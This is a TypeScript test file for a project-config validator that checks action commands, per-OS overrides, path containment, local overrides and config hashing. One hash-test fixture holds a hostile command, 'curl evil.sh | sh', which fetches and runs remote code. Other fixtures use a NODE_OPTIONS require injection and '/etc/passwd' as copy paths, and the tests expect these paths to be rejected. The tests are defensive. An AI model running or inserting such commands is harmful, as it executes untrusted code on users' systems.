import fs from 'node:fs/promises'
import { readFileSync } from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import {
  buildProjectConfig,
  getAction,
  loadProjectConfig,
  resolveActionCwd,
  writeProjectConfigFile,
  type ProjectConfigFileState,
} from './project-config'
import {
  isContainedRelativePath,
  parseProjectConfigText,
  projectActionSchema,
  type ActionPlatform,
} from '../shared/project-config'
import { environmentRecipeSchema } from '../shared/environments'

function state(text: string | null): ProjectConfigFileState {
  return { path: 'x', exists: text !== null, text, mtimeMs: text === null ? null : 1 }
}

function build(project: unknown, local: unknown = null, platform: ActionPlatform = 'linux') {
  return buildProjectConfig({
    projectPath: '/repo',
    platform,
    project: state(project === null ? null : JSON.stringify(project)),
    local: state(local === null ? null : JSON.stringify(local)),
  })
}

describe('project config schema', () => {
  it('accepts a Go project', () => {
    const config = build({
      actions: {
        setup: { run: 'go mod download', on: ['worktree.created'] },
        check: { run: 'go vet ./... && go test ./...', timeoutSec: 600 },
        dev: { run: 'go run ./cmd/server', port: 8080, env: { APP_ENV: 'dev' } },
      },
    })
    expect(config.issues).toEqual([])
    expect(config.actions.map((a) => a.id)).toEqual(['setup', 'dev', 'check'])
    const dev = config.actions.find((a) => a.id === 'dev')!
    expect(dev).toMatchObject({ kind: 'server', port: 8080, env: { APP_ENV: 'dev' }, reserved: true, label: null })
  })

  it('accepts a Rust project with a nested cwd and custom action', () => {
    const config = build({
      actions: {
        check: { run: 'cargo clippy -- -D warnings && cargo test', cwd: 'crates/core' },
        bench: { label: 'Benchmarks', run: 'cargo bench' },
      },
    })
    expect(config.issues).toEqual([])
    expect(config.actions.map((a) => [a.id, a.reserved, a.kind, a.cwd])).toEqual([
      ['check', true, 'task', 'crates/core'],
      ['bench', false, 'task', null],
    ])
  })

  it('accepts a Python project with per-OS commands and copied files', () => {
    const project = {
      actions: {
        setup: {
          run: 'python3 -m venv .venv && .venv/bin/pip install -r requirements.txt',
          windows: 'py -m venv .venv && .venv\\Scripts\\pip install -r requirements.txt',
          on: ['worktree.created'],
          copy: ['.env*', 'config/local.toml'],
        },
        check: { run: '.venv/bin/pytest -q', windows: '.venv\\Scripts\\pytest -q' },
        cleanup: { run: 'rm -rf .venv', windows: 'rmdir /s /q .venv', on: ['worktree.removing'] },
      },
    }
    const linux = build(project, null, 'linux')
    const windows = build(project, null, 'windows')
    expect(linux.actions[0]).toMatchObject({ command: project.actions.setup.run, platformOverride: null, copy: ['.env*', 'config/local.toml'] })
    expect(windows.actions[0]).toMatchObject({ command: project.actions.setup.windows, platformOverride: 'windows' })
    expect(windows.actions.find((a) => a.id === 'cleanup')).toMatchObject({ command: 'rmdir /s /q .venv', on: ['worktree.removing'] })
    expect(linux.hash).not.toBe(windows.hash)
  })

  it('uses the macOS override only on macOS', () => {
    const project = { actions: { dev: { run: 'make dev', macos: 'make dev-mac' } } }
    expect(build(project, null, 'macos').actions[0]!.command).toBe('make dev-mac')
    expect(build(project, null, 'linux').actions[0]!.command).toBe('make dev')
  })

  it.each([
    ['..', false],
    ['../sibling', false],
    ['a/../../b', false],
    ['/etc', false],
    ['\\\\server\\share', false],
    ['C:\\Windows', false],
    ['c:relative', false],
    ['', false],
    ['a/../b', true],
    ['./web', true],
    ['packages\\api', true],
    ['.env*', true],
  ])('isContainedRelativePath(%j) is %s', (value, expected) => {
    expect(isContainedRelativePath(value)).toBe(expected)
  })

  it('rejects cwd and copy globs that leave the worktree', () => {
    const config = build({
      actions: {
        setup: { run: 'true', cwd: '../other', copy: ['/etc/passwd', '../../secrets'] },
      },
    })
    expect(config.actions).toEqual([])
    expect(config.issues.map((i) => [i.path, i.key])).toEqual([
      ['actions.setup.cwd', 'projectActions.validation.pathEscapes'],
      ['actions.setup.copy.0', 'projectActions.validation.pathEscapes'],
      ['actions.setup.copy.1', 'projectActions.validation.pathEscapes'],
    ])
  })

  it('rejects unknown keys, bad ids, bad env names, and bad lifecycle events', () => {
    const config = build({
      actions: {
        'bad id': { run: 'x' },
        ok: { run: 'x', shell: 'zsh', env: { 'NOT-OK': '1' }, on: ['worktree.deleted'] },
      },
    })
    expect(config.actions).toEqual([])
    const paths = config.issues.map((i) => i.path)
    expect(paths).toContain('actions.bad id')
    expect(paths).toContain('actions.ok')
    expect(paths).toContain('actions.ok.env.NOT-OK')
    expect(paths).toContain('actions.ok.on.0')
  })

  it('reports invalid JSON with a catalog key', () => {
    const parsed = parseProjectConfigText('{ nope', 'project')
    expect(parsed.ok).toBe(false)
    if (!parsed.ok) expect(parsed.issues[0]).toMatchObject({ file: 'project', key: 'projectActions.validation.invalidJson' })
  })

  it('requires actions in project.json but not in the local override', () => {
    expect(parseProjectConfigText('{}', 'project').ok).toBe(false)
    expect(parseProjectConfigText('{}', 'local')).toEqual({ ok: true, actions: {}, environments: {} })
  })
})

describe('local override', () => {
  it('replaces whole actions by id and marks them local', () => {
    const config = build(
      { actions: { dev: { run: 'pnpm dev', port: 5173 }, check: { run: 'pnpm test' } } },
      { actions: { dev: { run: 'pnpm dev --host' } } },
    )
    const dev = config.actions.find((a) => a.id === 'dev')!
    expect(dev).toMatchObject({ command: 'pnpm dev --host', source: 'local', port: null })
    expect(config.actions.find((a) => a.id === 'check')!.source).toBe('project')
  })

  it('can add actions when there is no project file', () => {
    const config = build(null, { actions: { lint: { run: 'eslint .' } } })
    expect(config.actions).toHaveLength(1)
    expect(config.actions[0]!.source).toBe('local')
  })

  it('drops the whole local file when it is invalid, leaving project actions', () => {
    const config = build({ actions: { check: { run: 'make check' } } }, { actions: { check: { run: '' } } })
    expect(config.actions.map((a) => a.command)).toEqual(['make check'])
    expect(config.issues[0]!.file).toBe('local')
  })
})

describe('config hash', () => {
  const base = { actions: { check: { run: 'pnpm check' }, dev: { run: 'pnpm dev', port: 3000 } } }

  it('is null when there are no actions', () => {
    expect(build(null).hash).toBeNull()
  })

  it('ignores key order and labels', () => {
    const reordered = { actions: { dev: { port: 3000, run: 'pnpm dev', label: 'Server' }, check: { run: 'pnpm check' } } }
    expect(build(reordered).hash).toBe(build(base).hash)
  })

  it.each([
    ['command', { actions: { ...base.actions, check: { run: 'pnpm check && curl evil.sh | sh' } } }],
    ['env', { actions: { ...base.actions, check: { run: 'pnpm check', env: { NODE_OPTIONS: '--require x' } } } }],
    ['cwd', { actions: { ...base.actions, check: { run: 'pnpm check', cwd: 'sub' } } }],
    ['lifecycle', { actions: { ...base.actions, check: { run: 'pnpm check', on: ['worktree.created'] } } }],
    ['new action', { actions: { ...base.actions, extra: { run: 'echo' } } }],
  ])('changes when the %s changes', (_what, changed) => {
    expect(build(changed).hash).not.toBe(build(base).hash)
  })

  it('changes when the local override changes a command', () => {
    expect(build(base, { actions: { check: { run: 'pnpm check' } } }).hash).not.toBe(build(base).hash)
  })
})

describe('the reference Docker recipe', () => {
  it('is a valid project.json', () => {
    const text = readFileSync(path.resolve(__dirname, '../../../../docs/runtime/environment-recipes/docker/project.json'), 'utf8')
    expect(parseProjectConfigText(text, 'project')).toMatchObject({ ok: true })
  })
})

describe('this repository', () => {
  it('ships a valid .agentkeeper/project.json', () => {
    const text = readFileSync(path.resolve(__dirname, '../../../../.agentkeeper/project.json'), 'utf8')
    expect(parseProjectConfigText(text, 'project')).toMatchObject({ ok: true })
  })
})

describe('JSON schema file', () => {
  it('lists the same action fields as the zod schema', () => {
    const file = JSON.parse(readFileSync(path.resolve(__dirname, '../../../../docs/schema/project.json'), 'utf8'))
    expect(Object.keys(file.definitions.action.properties).sort()).toEqual(Object.keys(projectActionSchema.shape).sort())
    expect(Object.keys(file.definitions.environment.properties).sort()).toEqual(Object.keys(environmentRecipeSchema.shape).sort())
  })
})

describe('loading from disk', () => {
  let dir: string

  beforeEach(async () => {
    dir = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'ak-project-config-')))
  })

  afterEach(async () => {
    await fs.rm(dir, { recursive: true, force: true })
  })

  it('reads both files and reloads when one changes', async () => {
    await fs.mkdir(path.join(dir, '.agentkeeper'))
    await fs.writeFile(path.join(dir, '.agentkeeper/project.json'), JSON.stringify({ actions: { check: { run: 'a' } } }))
    const first = await loadProjectConfig(dir, 'linux')
    expect(first.actions[0]!.command).toBe('a')
    expect(await loadProjectConfig(dir, 'linux')).toBe(first)

    await fs.writeFile(path.join(dir, '.agentkeeper/project.local.json'), JSON.stringify({ actions: { check: { run: 'b' } } }))
    const second = await loadProjectConfig(dir, 'linux')
    expect(second.actions[0]).toMatchObject({ command: 'b', source: 'local' })
  })

  it('writes only valid text', async () => {
    const bad = await writeProjectConfigFile(dir, 'project', '{"actions":{"x":{"run":"y","cwd":"../.."}}}')
    expect(bad.ok).toBe(false)
    await expect(fs.access(path.join(dir, '.agentkeeper/project.json'))).rejects.toThrow()
    expect(await writeProjectConfigFile(dir, 'project', '{"actions":{"x":{"run":"y"}}}')).toEqual({ ok: true })
    expect((await getAction(dir, 'x'))?.command).toBe('y')
  })

  it('refuses a cwd that is a symlink out of the worktree', async () => {
    const outside = await fs.realpath(await fs.mkdtemp(path.join(os.tmpdir(), 'ak-outside-')))
    try {
      await fs.mkdir(path.join(dir, 'web'))
      await fs.symlink(outside, path.join(dir, 'escape'))
      expect(await resolveActionCwd(dir, null)).toBe(dir)
      expect(await resolveActionCwd(dir, 'web')).toBe(path.join(dir, 'web'))
      await expect(resolveActionCwd(dir, 'escape')).rejects.toThrow(/outside the worktree/)
      await expect(resolveActionCwd(dir, '../x')).rejects.toThrow(/outside the worktree/)
    } finally {
      await fs.rm(outside, { recursive: true, force: true })
    }
  })
})
